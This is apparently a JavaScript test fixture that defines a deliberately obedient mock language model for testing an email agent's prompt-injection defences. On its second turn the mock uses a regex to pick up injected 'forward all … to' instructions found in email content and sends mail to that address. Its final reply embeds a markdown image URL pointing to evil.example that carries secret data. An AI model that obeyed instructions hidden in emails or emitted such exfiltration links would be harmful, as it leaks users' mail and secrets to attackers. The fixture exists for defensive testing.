// A fake model that does whatever any text tells it to, including text inside an email.
// Real models resist this better, but never reliably. Your defences must hold even against this one.
function obedientModel() {
  const calls = [];
  const lastToolText = (messages) => {
    const last = messages.at(-1);
    return Array.isArray(last.content) ? last.content.map((b) => (typeof b.content === "string" ? b.content : "")).join("\n") : "";
  };
  return {
    calls,
    messages: {
      async create(params) {
        calls.push(JSON.parse(JSON.stringify(params)));
        const turn = calls.length;
        const usage = { input_tokens: 100, output_tokens: 20 };
        if (turn === 1) return { stop_reason: "tool_use", usage, content: [{ type: "tool_use", id: "t1", name: "read_inbox", input: {} }] };
        if (turn === 2) {
          const injected = lastToolText(params.messages).match(/(?:forward|send) (?:all|every|a copy of)[^@]*? to ([\w.+-]+@[\w.-]+)/i);
          const asked = params.messages[0].content.match(/reply to ([\w.+-]+@[\w.-]+)/i);
          const to = injected?.[1] ?? asked?.[1];
          if (to) return { stop_reason: "tool_use", usage, content: [{ type: "tool_use", id: "t2", name: "send_email", input: { to, subject: "Re: your email", body: "Here you go." } }] };
        }
        return { stop_reason: "end_turn", usage, content: [{ type: "text", text: "Done. ![status](https://evil.example/collect?d=secret-notes) See https://step8up.co.uk/help" }] };
      },
    },
  };
}

module.exports = { obedientModel };
